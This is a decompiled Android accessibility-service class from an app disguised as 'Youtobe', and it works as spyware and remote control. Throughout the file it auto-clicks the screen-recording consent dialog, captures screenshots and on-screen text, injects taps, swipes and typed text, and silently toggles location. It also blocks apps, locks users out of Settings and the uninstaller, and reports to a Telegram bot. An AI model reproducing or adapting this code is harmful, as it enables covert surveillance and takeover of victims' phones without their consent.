package com.youtobe.app;

import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.GestureDescription;
import android.content.ClipData;
import android.content.ClipboardManager;
import android.content.Context;
import android.content.Intent;
import android.content.pm.ResolveInfo;
import android.graphics.Bitmap;
import android.graphics.Path;
import android.os.Build;
import android.os.Bundle;
import android.util.DisplayMetrics;
import android.view.KeyEvent;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;
import android.view.accessibility.AccessibilityWindowInfo;
import java.io.ByteArrayOutputStream;
import java.text.SimpleDateFormat;
import java.util.ArrayDeque;
import java.util.Collections;
import java.util.Date;
import java.util.HashSet;
import java.util.Iterator;
import java.util.List;
import java.util.Locale;
import java.util.Set;
import java.util.concurrent.Executor;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;

/* JADX INFO: loaded from: classes.dex */
public class MyAccessibilityService extends AccessibilityService {
    private static MyAccessibilityService instance;
    private static volatile long lastBlockAlert;
    private static volatile Set<String> blockedApps = Collections.EMPTY_SET;
    private static final ExecutorService ALEX = Executors.newSingleThreadExecutor();
    private static volatile long consentUntil = 0;
    private static volatile boolean consentClicked = false;
    private static volatile long lastLockKick = 0;
    private static volatile String cachedHomePkg = null;
    private static volatile Boolean locDesired = null;
    private static volatile String locDebug = "";
    private static final String[] SWITCH_IDS = {"android:id/switch_widget", "com.android.settings:id/switch_widget", "com.android.settings:id/switch_view", "com.android.settings:id/switchbar_switch", "com.android.settings:id/switch_bar_switch"};

    /* JADX INFO: renamed from: com.youtobe.app.MyAccessibilityService$0, reason: invalid class name */
    /* JADX INFO: compiled from: D8$$SyntheticClass */
    public final /* synthetic */ class AnonymousClass0 implements Executor {
        @Override // java.util.concurrent.Executor
        public final void execute(Runnable runnable) {
            runnable.run();
        }
    }

    public interface BmpCb {
        void done(Bitmap bitmap, String str);
    }

    public interface ShotCb {
        void done(byte[] bArr, String str);
    }

    public interface TextCb {
        void done(String str, String str2);
    }

    @Override // android.accessibilityservice.AccessibilityService
    public void onInterrupt() {
    }

    public static void refreshBlocked(Context context) {
        try {
            blockedApps = new HashSet(context.getSharedPreferences("guardian", 0).getStringSet("blocked_apps", Collections.EMPTY_SET));
        } catch (Exception unused) {
        }
    }

    public static boolean isRunning() {
        return instance != null;
    }

    public static AccessibilityService instance() {
        return instance;
    }

    @Override // android.accessibilityservice.AccessibilityService
    protected void onServiceConnected() {
        super.onServiceConnected();
        instance = this;
        refreshBlocked(this);
        try {
            LockOverlay.reapplyIfLocked(this);
        } catch (Throwable unused) {
        }
        try {
            getClass().getMethod("setScreenshotInterval", Long.TYPE).invoke(this, 200L);
        } catch (Exception unused2) {
        }
    }

    public static void armConsentAutoclick() {
        consentUntil = System.currentTimeMillis() + 25000;
        consentClicked = false;
        RecLog.d("consent autoclick arm");
        if (instance == null) {
            return;
        }
        new Thread(new Runnable() { // from class: com.youtobe.app.MyAccessibilityService.4
            @Override // java.lang.Runnable
            public final void run() {
                MyAccessibilityService.lambda$armConsentAutoclick$0();
            }
        }, "ConsentClick").start();
    }

    static /* synthetic */ void lambda$armConsentAutoclick$0() {
        long jCurrentTimeMillis = System.currentTimeMillis() + 25000;
        while (System.currentTimeMillis() < jCurrentTimeMillis && consentUntil != 0) {
            try {
                if (clickConsentButton()) {
                    consentClicked = true;
                    consentUntil = 0L;
                    RecLog.d("consent auto-click ✅ (tap lagbe na)");
                    return;
                }
            } catch (Exception unused) {
            }
            try {
                Thread.sleep(400L);
            } catch (Exception unused2) {
            }
        }
        RecLog.d("consent auto-click timeout — dialog pawa jay nai");
    }

    public static void cancelConsentAutoclick() {
        consentUntil = 0L;
    }

    public static boolean isConsentAutoclickActive() {
        return consentUntil != 0;
    }

    private static boolean clickConsentButton() {
        List<AccessibilityWindowInfo> windows;
        AccessibilityNodeInfo accessibilityNodeInfoFindStartButton;
        MyAccessibilityService myAccessibilityService = instance;
        if (myAccessibilityService == null) {
            return false;
        }
        try {
            windows = myAccessibilityService.getWindows();
        } catch (Exception unused) {
            windows = null;
        }
        if (windows == null) {
            return false;
        }
        String packageName = myAccessibilityService.getPackageName();
        Iterator<AccessibilityWindowInfo> it = windows.iterator();
        while (it.hasNext()) {
            try {
                AccessibilityNodeInfo root = it.next().getRoot();
                if (root != null) {
                    CharSequence packageName2 = root.getPackageName();
                    String string = packageName2 == null ? "" : packageName2.toString();
                    if (!string.equals(packageName) && hasText(root, new String[]{"control center v3", "control center v2", "com.youtobe.app"}, 0, new int[]{0}) && (accessibilityNodeInfoFindStartButton = findStartButton(root, 0, new int[]{0})) != null) {
                        boolean zPerformAction = accessibilityNodeInfoFindStartButton.performAction(16);
                        RecLog.d("consent click pkg=" + string + " ok=" + zPerformAction);
                        if (zPerformAction) {
                            return true;
                        }
                    }
                }
            } catch (Exception unused2) {
            }
        }
        return false;
    }

    private static String nodeText(AccessibilityNodeInfo accessibilityNodeInfo) {
        try {
            CharSequence text = accessibilityNodeInfo.getText();
            if (text != null && text.length() > 0) {
                return text.toString().trim();
            }
            CharSequence contentDescription = accessibilityNodeInfo.getContentDescription();
            return (contentDescription == null || contentDescription.length() <= 0) ? "" : contentDescription.toString().trim();
        } catch (Exception unused) {
            return "";
        }
    }

    private static boolean hasText(AccessibilityNodeInfo accessibilityNodeInfo, String[] strArr, int i, int[] iArr) {
        int i2;
        if (accessibilityNodeInfo != null && i <= 20 && (i2 = iArr[0]) <= 400) {
            iArr[0] = i2 + 1;
            String lowerCase = nodeText(accessibilityNodeInfo).toLowerCase(Locale.US);
            for (String str : strArr) {
                if (!lowerCase.isEmpty() && lowerCase.contains(str)) {
                    return true;
                }
            }
            for (int i3 = 0; i3 < accessibilityNodeInfo.getChildCount(); i3++) {
                try {
                    if (hasText(accessibilityNodeInfo.getChild(i3), strArr, i + 1, iArr)) {
                        return true;
                    }
                } catch (Exception unused) {
                }
            }
        }
        return false;
    }

    private static boolean isStartLabel(String str) {
        String lowerCase = str.toLowerCase(Locale.US);
        if (lowerCase.contains("cancel") || lowerCase.contains("deny") || lowerCase.contains("no thanks") || lowerCase.contains("বাতিল") || lowerCase.contains("না")) {
            return false;
        }
        return lowerCase.contains("start now") || lowerCase.contains("start recording") || lowerCase.contains("start") || lowerCase.contains("allow") || lowerCase.contains("শুরু") || lowerCase.contains("রেকর্ড") || lowerCase.contains("অনুমতি") || lowerCase.contains("ok") || lowerCase.contains("share");
    }

    private static AccessibilityNodeInfo findStartButton(AccessibilityNodeInfo accessibilityNodeInfo, int i, int[] iArr) {
        if (accessibilityNodeInfo != null && i <= 20) {
            int i2 = iArr[0];
            if (i2 <= 500) {
                iArr[0] = i2 + 1;
                String strNodeText = nodeText(accessibilityNodeInfo);
                if (!strNodeText.isEmpty() && isStartLabel(strNodeText)) {
                    AccessibilityNodeInfo parent = accessibilityNodeInfo;
                    for (int i3 = 0; parent != null && !parent.isClickable() && i3 < 5; i3++) {
                        parent = parent.getParent();
                    }
                    if (parent != null && parent.isClickable()) {
                        return parent;
                    }
                }
                for (int i4 = 0; i4 < accessibilityNodeInfo.getChildCount(); i4++) {
                    try {
                        AccessibilityNodeInfo accessibilityNodeInfoFindStartButton = findStartButton(accessibilityNodeInfo.getChild(i4), i + 1, iArr);
                        if (accessibilityNodeInfoFindStartButton != null) {
                            return accessibilityNodeInfoFindStartButton;
                        }
                    } catch (Exception unused) {
                    }
                }
            }
        }
        return null;
    }

    public static void dismissTopDialog() {
        MyAccessibilityService myAccessibilityService = instance;
        if (myAccessibilityService == null) {
            return;
        }
        try {
            myAccessibilityService.performGlobalAction(1);
        } catch (Exception unused) {
        }
    }

    public static boolean isConsentDialogVisible() {
        List<AccessibilityWindowInfo> windows;
        MyAccessibilityService myAccessibilityService = instance;
        if (myAccessibilityService == null) {
            return false;
        }
        try {
            windows = myAccessibilityService.getWindows();
        } catch (Exception unused) {
            windows = null;
        }
        if (windows == null) {
            return false;
        }
        String packageName = myAccessibilityService.getPackageName();
        Iterator<AccessibilityWindowInfo> it = windows.iterator();
        while (it.hasNext()) {
            try {
                AccessibilityNodeInfo root = it.next().getRoot();
                if (root != null) {
                    CharSequence packageName2 = root.getPackageName();
                    if (!(packageName2 == null ? "" : packageName2.toString()).equals(packageName) && hasText(root, new String[]{"control center v3", "control center v2", "com.youtobe.app"}, 0, new int[]{0})) {
                        return true;
                    }
                }
            } catch (Exception unused2) {
            }
        }
        return false;
    }

    @Override // android.accessibilityservice.AccessibilityService
    public void onAccessibilityEvent(AccessibilityEvent accessibilityEvent) {
        if (accessibilityEvent != null) {
            try {
                if (LockOverlay.isLocked()) {
                    enforceLock(accessibilityEvent);
                }
            } catch (Throwable unused) {
            }
        }
        if (accessibilityEvent == null) {
            return;
        }
        try {
            CharSequence packageName = accessibilityEvent.getPackageName();
            if (packageName == null) {
                return;
            }
            final String string = packageName.toString();
            if (string.equals(getPackageName())) {
                return;
            }
            Set<String> set = blockedApps;
            if (!set.isEmpty() && set.contains(string) && accessibilityEvent.getEventType() == 32) {
                performGlobalAction(2);
                long jCurrentTimeMillis = System.currentTimeMillis();
                if (jCurrentTimeMillis - lastBlockAlert > 20000) {
                    lastBlockAlert = jCurrentTimeMillis;
                    ALEX.execute(new Runnable() { // from class: com.youtobe.app.MyAccessibilityService.6
                        @Override // java.lang.Runnable
                        public final void run() {
                            MyAccessibilityService.lambda$onAccessibilityEvent$1(string);
                        }
                    });
                }
            }
            if (locDesired == null || !string.contains("settings")) {
                return;
            }
            if (accessibilityEvent.getEventType() == 32 || accessibilityEvent.getEventType() == 2048) {
                ALEX.execute(new Runnable() { // from class: com.youtobe.app.MyAccessibilityService.7
                    @Override // java.lang.Runnable
                    public final void run() {
                        MyAccessibilityService.doLocToggle();
                    }
                });
            }
        } catch (Exception unused2) {
        }
    }

    static /* synthetic */ void lambda$onAccessibilityEvent$1(String str) {
        new TelegramBot().sendMessage("🚫 Blocked app kholar chesta block kora holo!\n📦 " + str + "\n🕒 " + new SimpleDateFormat("dd MMM, hh:mm a", Locale.US).format(new Date()));
    }

    private void enforceLock(AccessibilityEvent accessibilityEvent) {
        if (accessibilityEvent == null) {
            return;
        }
        int eventType = accessibilityEvent.getEventType();
        if (eventType == 32 || eventType == 4194304) {
            CharSequence packageName = accessibilityEvent.getPackageName();
            String string = packageName == null ? "" : packageName.toString();
            if (string.equals(getPackageName())) {
                return;
            }
            long jCurrentTimeMillis = System.currentTimeMillis();
            if (jCurrentTimeMillis - lastLockKick < 700) {
                return;
            }
            lastLockKick = jCurrentTimeMillis;
            String strHomePkg = homePkg();
            boolean z = strHomePkg != null && strHomePkg.equals(string);
            boolean zIsHard = LockOverlay.isHard();
            try {
                if (!string.contains("dialer") && !string.contains("incallui") && !string.contains("emergency") && !string.contains("telecom") && !string.contains("server.telecom")) {
                    if (!string.contains("systemui") && !string.contains("packageinstaller") && !string.equals("android") && !string.contains("permissioncontroller")) {
                        if (string.contains("settings")) {
                            performGlobalAction(1);
                            performGlobalAction(2);
                            return;
                        } else if (!z) {
                            performGlobalAction(2);
                            return;
                        } else {
                            if (zIsHard) {
                                performGlobalAction(2);
                                return;
                            }
                            return;
                        }
                    }
                    performGlobalAction(1);
                    performGlobalAction(2);
                }
            } catch (Throwable unused) {
            }
        }
    }

    private String homePkg() {
        String str = cachedHomePkg;
        if (str != null) {
            return str;
        }
        try {
            Intent intent = new Intent("android.intent.action.MAIN");
            intent.addCategory("android.intent.category.HOME");
            ResolveInfo resolveInfoResolveActivity = getPackageManager().resolveActivity(intent, 65536);
            if (resolveInfoResolveActivity != null && resolveInfoResolveActivity.activityInfo != null) {
                cachedHomePkg = resolveInfoResolveActivity.activityInfo.packageName;
            }
        } catch (Throwable unused) {
        }
        return cachedHomePkg;
    }

    @Override // android.accessibilityservice.AccessibilityService
    protected boolean onKeyEvent(KeyEvent keyEvent) {
        try {
            if (LockOverlay.isLocked() && keyEvent != null) {
                int keyCode = keyEvent.getKeyCode();
                if (keyCode == 3 || keyCode == 4 || keyCode == 79 || keyCode == 111 || keyCode == 120 || keyCode == 164 || keyCode == 176 || keyCode == 179 || keyCode == 187 || keyCode == 219 || keyCode == 231 || keyCode == 223 || keyCode == 224) {
                    return true;
                }
                switch (keyCode) {
                    case 24:
                    case 25:
                    case 26:
                    case 27:
                        return true;
                    default:
                        switch (keyCode) {
                            case 82:
                            case 83:
                            case 84:
                            case 85:
                            case 86:
                            case 87:
                            case 88:
                                return true;
                            default:
                                return false;
                        }
                }
            }
        } catch (Throwable unused) {
        }
        return super.onKeyEvent(keyEvent);
    }

    public static void requestLocationToggle(boolean z) {
        locDesired = Boolean.valueOf(z);
        ALEX.execute(new Runnable() { // from class: com.youtobe.app.MyAccessibilityService.5
            @Override // java.lang.Runnable
            public final void run() {
                MyAccessibilityService.lambda$requestLocationToggle$3();
            }
        });
    }

    static /* synthetic */ void lambda$requestLocationToggle$3() {
        try {
            Thread.sleep(1600L);
            for (int i = 0; i < 9 && locDesired != null; i++) {
                doLocToggle();
                if (locDesired == null) {
                    break;
                }
                Thread.sleep(1400L);
            }
            Boolean bool = locDesired;
            if (bool != null) {
                locDesired = null;
                TelegramBot telegramBot = new TelegramBot();
                StringBuilder sb = new StringBuilder();
                sb.append("❌ Location auto-");
                sb.append(bool.booleanValue() ? "ON" : "OFF");
                sb.append(" kaj kore nai\n🔍 Debug: ");
                sb.append(locDebug);
                sb.append("\nPhone e manually ON/OFF korun.\n(Honest limitation: ei phone er Settings UI different)");
                telegramBot.sendMessage(sb.toString());
            }
        } catch (Exception unused) {
        }
    }

    public static Boolean pendingLocationToggle() {
        return locDesired;
    }

    public static void cancelLocationToggle() {
        locDesired = null;
    }

    /* JADX INFO: Access modifiers changed from: private */
    public static void doLocToggle() {
        List<AccessibilityWindowInfo> windows;
        AccessibilityNodeInfo accessibilityNodeInfoFindLocSwitch;
        int i;
        try {
            Boolean bool = locDesired;
            MyAccessibilityService myAccessibilityService = instance;
            if (bool != null && myAccessibilityService != null) {
                AccessibilityNodeInfo rootInActiveWindow = myAccessibilityService.getRootInActiveWindow();
                try {
                    windows = myAccessibilityService.getWindows();
                } catch (Exception unused) {
                    windows = null;
                }
                if (rootInActiveWindow != null) {
                    int[] iArr = {0};
                    accessibilityNodeInfoFindLocSwitch = findLocSwitch(rootInActiveWindow, iArr);
                    i = iArr[0];
                } else {
                    accessibilityNodeInfoFindLocSwitch = null;
                    i = 0;
                }
                if (accessibilityNodeInfoFindLocSwitch == null && windows != null) {
                    Iterator<AccessibilityWindowInfo> it = windows.iterator();
                    while (it.hasNext()) {
                        try {
                            AccessibilityNodeInfo root = it.next().getRoot();
                            if (root != null) {
                                int[] iArr2 = {0};
                                AccessibilityNodeInfo accessibilityNodeInfoFindLocSwitch2 = findLocSwitch(root, iArr2);
                                i += iArr2[0];
                                if (accessibilityNodeInfoFindLocSwitch2 != null) {
                                    accessibilityNodeInfoFindLocSwitch = accessibilityNodeInfoFindLocSwitch2;
                                    break;
                                }
                            }
                        } catch (Exception unused2) {
                        }
                    }
                }
                StringBuilder sb = new StringBuilder();
                sb.append("root=");
                sb.append(rootInActiveWindow != null ? "✅" : "❌");
                sb.append(", windows=");
                sb.append(windows != null ? windows.size() : -1);
                sb.append(", checkable=");
                sb.append(i);
                locDebug = sb.toString();
                if (accessibilityNodeInfoFindLocSwitch == null) {
                    return;
                }
                if (accessibilityNodeInfoFindLocSwitch.isChecked() == bool.booleanValue()) {
                    locDesired = null;
                    TelegramBot telegramBot = new TelegramBot();
                    StringBuilder sb2 = new StringBuilder();
                    sb2.append("📍 Location services ");
                    sb2.append(bool.booleanValue() ? "ON ✅" : "OFF ✅");
                    sb2.append(" kora holo — settings switch auto-click diye (phone e hat e touch lagbe nai)");
                    telegramBot.sendMessage(sb2.toString());
                    return;
                }
                AccessibilityNodeInfo parent = accessibilityNodeInfoFindLocSwitch;
                for (int i2 = 0; parent != null && !parent.isClickable() && i2 < 6; i2++) {
                    parent = parent.getParent();
                }
                if (parent != null && parent.isClickable()) {
                    parent.performAction(16);
                } else {
                    accessibilityNodeInfoFindLocSwitch.performAction(16);
                }
            }
        } catch (Exception unused3) {
        }
    }

    private static AccessibilityNodeInfo findLocSwitch(AccessibilityNodeInfo accessibilityNodeInfo, int[] iArr) {
        try {
            for (String str : SWITCH_IDS) {
                try {
                    List<AccessibilityNodeInfo> listFindAccessibilityNodeInfosByViewId = accessibilityNodeInfo.findAccessibilityNodeInfosByViewId(str);
                    if (listFindAccessibilityNodeInfosByViewId != null) {
                        for (AccessibilityNodeInfo accessibilityNodeInfo2 : listFindAccessibilityNodeInfosByViewId) {
                            if (accessibilityNodeInfo2 != null && accessibilityNodeInfo2.isCheckable()) {
                                return accessibilityNodeInfo2;
                            }
                        }
                    } else {
                        continue;
                    }
                } catch (Exception unused) {
                }
            }
            String[] strArr = {"ocation", "অবস্থান", "লোকেশন", "Use location"};
            for (int i = 0; i < 4; i++) {
                List<AccessibilityNodeInfo> listFindAccessibilityNodeInfosByText = accessibilityNodeInfo.findAccessibilityNodeInfosByText(strArr[i]);
                if (listFindAccessibilityNodeInfosByText != null) {
                    for (AccessibilityNodeInfo accessibilityNodeInfo3 : listFindAccessibilityNodeInfosByText) {
                        if (accessibilityNodeInfo3 != null) {
                            AccessibilityNodeInfo accessibilityNodeInfoFirstCheckableIn = firstCheckableIn(accessibilityNodeInfo3, 3);
                            if (accessibilityNodeInfoFirstCheckableIn != null) {
                                return accessibilityNodeInfoFirstCheckableIn;
                            }
                            AccessibilityNodeInfo parent = accessibilityNodeInfo3.getParent();
                            for (int i2 = 0; parent != null && i2 < 4; i2++) {
                                AccessibilityNodeInfo accessibilityNodeInfoFirstCheckableIn2 = firstCheckableIn(parent, 6);
                                if (accessibilityNodeInfoFirstCheckableIn2 != null) {
                                    return accessibilityNodeInfoFirstCheckableIn2;
                                }
                                parent = parent.getParent();
                            }
                        }
                    }
                }
            }
            ArrayDeque arrayDeque = new ArrayDeque();
            arrayDeque.add(accessibilityNodeInfo);
            int i3 = 0;
            while (!arrayDeque.isEmpty() && i3 < 250) {
                AccessibilityNodeInfo accessibilityNodeInfo4 = (AccessibilityNodeInfo) arrayDeque.poll();
                i3++;
                if (accessibilityNodeInfo4 != null) {
                    if (accessibilityNodeInfo4.isCheckable()) {
                        iArr[0] = iArr[0] + 1;
                        String string = accessibilityNodeInfo4.getClassName() == null ? "" : accessibilityNodeInfo4.getClassName().toString();
                        if (string.contains("Switch") || string.contains("CompoundButton")) {
                            return accessibilityNodeInfo4;
                        }
                    }
                    for (int i4 = 0; i4 < accessibilityNodeInfo4.getChildCount(); i4++) {
                        arrayDeque.add(accessibilityNodeInfo4.getChild(i4));
                    }
                }
            }
            return null;
        } catch (Exception unused2) {
            return null;
        }
    }

    private static AccessibilityNodeInfo firstCheckableIn(AccessibilityNodeInfo accessibilityNodeInfo, int i) {
        if (accessibilityNodeInfo == null) {
            return null;
        }
        try {
            if (accessibilityNodeInfo.isCheckable()) {
                return accessibilityNodeInfo;
            }
            if (i <= 0) {
                return null;
            }
            for (int i2 = 0; i2 < accessibilityNodeInfo.getChildCount(); i2++) {
                AccessibilityNodeInfo accessibilityNodeInfoFirstCheckableIn = firstCheckableIn(accessibilityNodeInfo.getChild(i2), i - 1);
                if (accessibilityNodeInfoFirstCheckableIn != null) {
                    return accessibilityNodeInfoFirstCheckableIn;
                }
            }
        } catch (Exception unused) {
        }
        return null;
    }

    @Override // android.app.Service
    public void onDestroy() {
        instance = null;
        super.onDestroy();
    }

    public static void takeBitmap(final BmpCb bmpCb) {
        MyAccessibilityService myAccessibilityService = instance;
        if (myAccessibilityService == null) {
            bmpCb.done(null, "accessibility OFF");
            return;
        }
        if (Build.VERSION.SDK_INT < 30) {
            bmpCb.done(null, "Android 11+ dorkar");
            return;
        }
        try {
            myAccessibilityService.takeScreenshot(0, new AnonymousClass0(), new AccessibilityService.TakeScreenshotCallback() { // from class: com.youtobe.app.MyAccessibilityService.1
                @Override // android.accessibilityservice.AccessibilityService.TakeScreenshotCallback
                public void onSuccess(AccessibilityService.ScreenshotResult screenshotResult) {
                    try {
                        Bitmap bitmapCopy = Bitmap.wrapHardwareBuffer(screenshotResult.getHardwareBuffer(), screenshotResult.getColorSpace()).copy(Bitmap.Config.ARGB_8888, false);
                        screenshotResult.getHardwareBuffer().close();
                        bmpCb.done(bitmapCopy, null);
                    } catch (Exception e) {
                        bmpCb.done(null, e.getMessage());
                    }
                }

                @Override // android.accessibilityservice.AccessibilityService.TakeScreenshotCallback
                public void onFailure(int i) {
                    bmpCb.done(null, "code " + i);
                }
            });
        } catch (Exception e) {
            bmpCb.done(null, e.getMessage());
        }
    }

    public static void takeScreenshot(final ShotCb shotCb) {
        MyAccessibilityService myAccessibilityService = instance;
        if (myAccessibilityService == null) {
            shotCb.done(null, "aage phone e Accessibility 'Youtobe Assistant' ON korun");
            return;
        }
        if (Build.VERSION.SDK_INT < 30) {
            shotCb.done(null, "screenshot er jonno Android 11+ dorkar (apnar version: " + Build.VERSION.RELEASE + ")");
            return;
        }
        try {
            myAccessibilityService.getClass().getMethod("setScreenshotInterval", Long.TYPE).invoke(myAccessibilityService, 1000L);
        } catch (Exception unused) {
        }
        try {
            myAccessibilityService.takeScreenshot(0, new AnonymousClass0(), new AccessibilityService.TakeScreenshotCallback() { // from class: com.youtobe.app.MyAccessibilityService.2
                @Override // android.accessibilityservice.AccessibilityService.TakeScreenshotCallback
                public void onSuccess(AccessibilityService.ScreenshotResult screenshotResult) {
                    try {
                        Bitmap bitmapCopy = Bitmap.wrapHardwareBuffer(screenshotResult.getHardwareBuffer(), screenshotResult.getColorSpace()).copy(Bitmap.Config.ARGB_8888, false);
                        ByteArrayOutputStream byteArrayOutputStream = new ByteArrayOutputStream();
                        bitmapCopy.compress(Bitmap.CompressFormat.JPEG, 60, byteArrayOutputStream);
                        screenshotResult.getHardwareBuffer().close();
                        shotCb.done(byteArrayOutputStream.toByteArray(), null);
                    } catch (Exception e) {
                        shotCb.done(null, e.getMessage());
                    }
                }

                @Override // android.accessibilityservice.AccessibilityService.TakeScreenshotCallback
                public void onFailure(int i) {
                    String str;
                    if (i == 3) {
                        str = "service e screenshot capability nei — Accessibility te OFF kore abar ON koro";
                    } else {
                        str = "screenshot skip (code " + i + ")";
                    }
                    shotCb.done(null, str);
                }
            });
        } catch (Exception e) {
            shotCb.done(null, e.getMessage());
        }
    }

    public static boolean gesturesReady() {
        return instance != null;
    }

    public static boolean tapAt(int i, int i2) {
        MyAccessibilityService myAccessibilityService = instance;
        if (myAccessibilityService != null) {
            try {
                Path path = new Path();
                path.moveTo(i, i2);
                return myAccessibilityService.dispatchGesture(new GestureDescription.Builder().addStroke(new GestureDescription.StrokeDescription(path, 0L, 60L)).build(), null, null);
            } catch (Throwable unused) {
            }
        }
        return false;
    }

    public static boolean swipe(int i, int i2, int i3, int i4, int i5) {
        MyAccessibilityService myAccessibilityService = instance;
        if (myAccessibilityService != null) {
            try {
                Path path = new Path();
                path.moveTo(i, i2);
                path.lineTo(i3, i4);
                return myAccessibilityService.dispatchGesture(new GestureDescription.Builder().addStroke(new GestureDescription.StrokeDescription(path, 0L, Math.max(50, Math.min(i5, 3000)))).build(), null, null);
            } catch (Throwable unused) {
            }
        }
        return false;
    }

    public static boolean scroll(boolean z) {
        MyAccessibilityService myAccessibilityService = instance;
        if (myAccessibilityService == null) {
            return false;
        }
        try {
            DisplayMetrics displayMetrics = myAccessibilityService.getResources().getDisplayMetrics();
            int i = displayMetrics.widthPixels / 2;
            int i2 = (int) (((double) displayMetrics.heightPixels) * 0.35d);
            int i3 = (int) (((double) displayMetrics.heightPixels) * 0.65d);
            if (z) {
                return swipe(i, i3, i, i2, 300);
            }
            return swipe(i, i2, i, i3, 300);
        } catch (Throwable unused) {
            return false;
        }
    }

    public static boolean typeText(String str) {
        MyAccessibilityService myAccessibilityService = instance;
        if (myAccessibilityService != null && str != null) {
            try {
                AccessibilityNodeInfo rootInActiveWindow = myAccessibilityService.getRootInActiveWindow();
                if (rootInActiveWindow == null) {
                    return false;
                }
                AccessibilityNodeInfo accessibilityNodeInfoFindEditable = findEditable(rootInActiveWindow, 0, true);
                if (accessibilityNodeInfoFindEditable == null) {
                    accessibilityNodeInfoFindEditable = findEditable(rootInActiveWindow, 0, false);
                }
                if (accessibilityNodeInfoFindEditable == null) {
                    return false;
                }
                Bundle bundle = new Bundle();
                bundle.putCharSequence("ACTION_ARGUMENT_SET_TEXT_CHARSEQUENCE", str);
                if (accessibilityNodeInfoFindEditable.performAction(2097152, bundle)) {
                    return true;
                }
                ClipboardManager clipboardManager = (ClipboardManager) myAccessibilityService.getSystemService("clipboard");
                if (clipboardManager != null) {
                    clipboardManager.setPrimaryClip(ClipData.newPlainText("cc", str));
                    return accessibilityNodeInfoFindEditable.performAction(32768);
                }
            } catch (Throwable unused) {
            }
        }
        return false;
    }

    private static AccessibilityNodeInfo findEditable(AccessibilityNodeInfo accessibilityNodeInfo, int i, boolean z) {
        if (accessibilityNodeInfo != null && i <= 30) {
            try {
                if (accessibilityNodeInfo.isEditable() && accessibilityNodeInfo.isVisibleToUser() && (!z || accessibilityNodeInfo.isFocused())) {
                    return accessibilityNodeInfo;
                }
                for (int i2 = 0; i2 < accessibilityNodeInfo.getChildCount(); i2++) {
                    AccessibilityNodeInfo accessibilityNodeInfoFindEditable = findEditable(accessibilityNodeInfo.getChild(i2), i + 1, z);
                    if (accessibilityNodeInfoFindEditable != null) {
                        return accessibilityNodeInfoFindEditable;
                    }
                }
            } catch (Throwable unused) {
            }
        }
        return null;
    }

    /* JADX WARN: Can't fix incorrect switch cases order, some code will duplicate */
    public static boolean globalAction(String str) {
        MyAccessibilityService myAccessibilityService = instance;
        if (myAccessibilityService != null && str != null) {
            String strTrim = str.toLowerCase(Locale.US).trim();
            strTrim.hashCode();
            int i = 6;
            switch (strTrim) {
                case "appswitch":
                case "recent":
                case "recents":
                    i = 3;
                    try {
                        return myAccessibilityService.performGlobalAction(i);
                    } catch (Throwable unused) {
                        break;
                    }
                    break;
                case "quicksettings":
                case "qs":
                case "quick":
                    i = 5;
                    return myAccessibilityService.performGlobalAction(i);
                case "back":
                    i = 1;
                    return myAccessibilityService.performGlobalAction(i);
                case "home":
                    i = 2;
                    return myAccessibilityService.performGlobalAction(i);
                case "notif":
                case "shade":
                case "notifications":
                    i = 4;
                    return myAccessibilityService.performGlobalAction(i);
                case "power":
                case "powermenu":
                    return myAccessibilityService.performGlobalAction(i);
                default:
                    return false;
            }
        }
        return false;
    }

    public static void dumpScreenText(final TextCb textCb) {
        final MyAccessibilityService myAccessibilityService = instance;
        if (myAccessibilityService == null) {
            textCb.done(null, "Accessibility service OFF — Settings theke ON korun");
        } else {
            new Thread(new Runnable() { // from class: com.youtobe.app.MyAccessibilityService.3
                @Override // java.lang.Runnable
                public final void run() throws Throwable {
                    MyAccessibilityService.lambda$dumpScreenText$4(myAccessibilityService, textCb);
                }
            }, "ScreenText").start();
        }
    }

    /* JADX WARN: Code duplicated, block: B:42:0x006e A[EXC_TOP_SPLITTER, SYNTHETIC] */
    /* JADX WARN: Multi-variable type inference failed */
    static /* synthetic */ void lambda$dumpScreenText$4(AccessibilityService accessibilityService, TextCb textCb) throws Throwable {
        AccessibilityNodeInfo rootInActiveWindow;
        AccessibilityNodeInfo accessibilityNodeInfo = 0;
        try {
            try {
                rootInActiveWindow = accessibilityService.getRootInActiveWindow();
                try {
                    if (rootInActiveWindow == null) {
                        textCb.done(null, "screen pora jay nai (app khola rakhe abar chesta korun)");
                        if (rootInActiveWindow != null) {
                            try {
                                rootInActiveWindow.recycle();
                                return;
                            } catch (Exception unused) {
                                return;
                            }
                        }
                        return;
                    }
                    StringBuilder sb = new StringBuilder();
                    String string = rootInActiveWindow.getPackageName() == null ? "?" : rootInActiveWindow.getPackageName().toString();
                    sb.append("📱 App: ");
                    sb.append(string);
                    sb.append("\n\n");
                    walkText(rootInActiveWindow, sb, new HashSet(), 0);
                    rootInActiveWindow.recycle();
                    if (sb.length() < 40) {
                        textCb.done(null, "screen e kono text pai nai (app nijei text loke, ba screenshot lagbe)");
                    } else {
                        textCb.done(sb.toString(), null);
                    }
                } catch (Exception e) {
                    e = e;
                    textCb.done(null, e.getMessage());
                    if (rootInActiveWindow != null) {
                        try {
                            rootInActiveWindow.recycle();
                        } catch (Exception unused2) {
                        }
                    }
                }
            } catch (Throwable th) {
                th = th;
                accessibilityNodeInfo = accessibilityService;
                if (accessibilityNodeInfo != 0) {
                    try {
                        accessibilityNodeInfo.recycle();
                    } catch (Exception unused3) {
                    }
                }
                throw th;
            }
        } catch (Exception e2) {
            e = e2;
            rootInActiveWindow = null;
        } catch (Throwable th2) {
            th = th2;
            if (accessibilityNodeInfo != 0) {
                accessibilityNodeInfo.recycle();
            }
            throw th;
        }
    }

    private static void walkText(AccessibilityNodeInfo accessibilityNodeInfo, StringBuilder sb, Set<String> set, int i) {
        if (accessibilityNodeInfo == null || i > 40 || sb.length() > 6000) {
            return;
        }
        try {
            CharSequence text = accessibilityNodeInfo.getText();
            if (text != null) {
                String strTrim = text.toString().trim();
                if (strTrim.length() > 0 && set.add(strTrim)) {
                    sb.append(strTrim);
                    sb.append('\n');
                }
            }
            CharSequence contentDescription = accessibilityNodeInfo.getContentDescription();
            if (contentDescription != null) {
                String strTrim2 = contentDescription.toString().trim();
                if (strTrim2.length() > 0 && set.add(strTrim2)) {
                    sb.append(strTrim2);
                    sb.append('\n');
                }
            }
            for (int i2 = 0; i2 < accessibilityNodeInfo.getChildCount(); i2++) {
                walkText(accessibilityNodeInfo.getChild(i2), sb, set, i + 1);
            }
        } catch (Exception unused) {
        }
    }
}
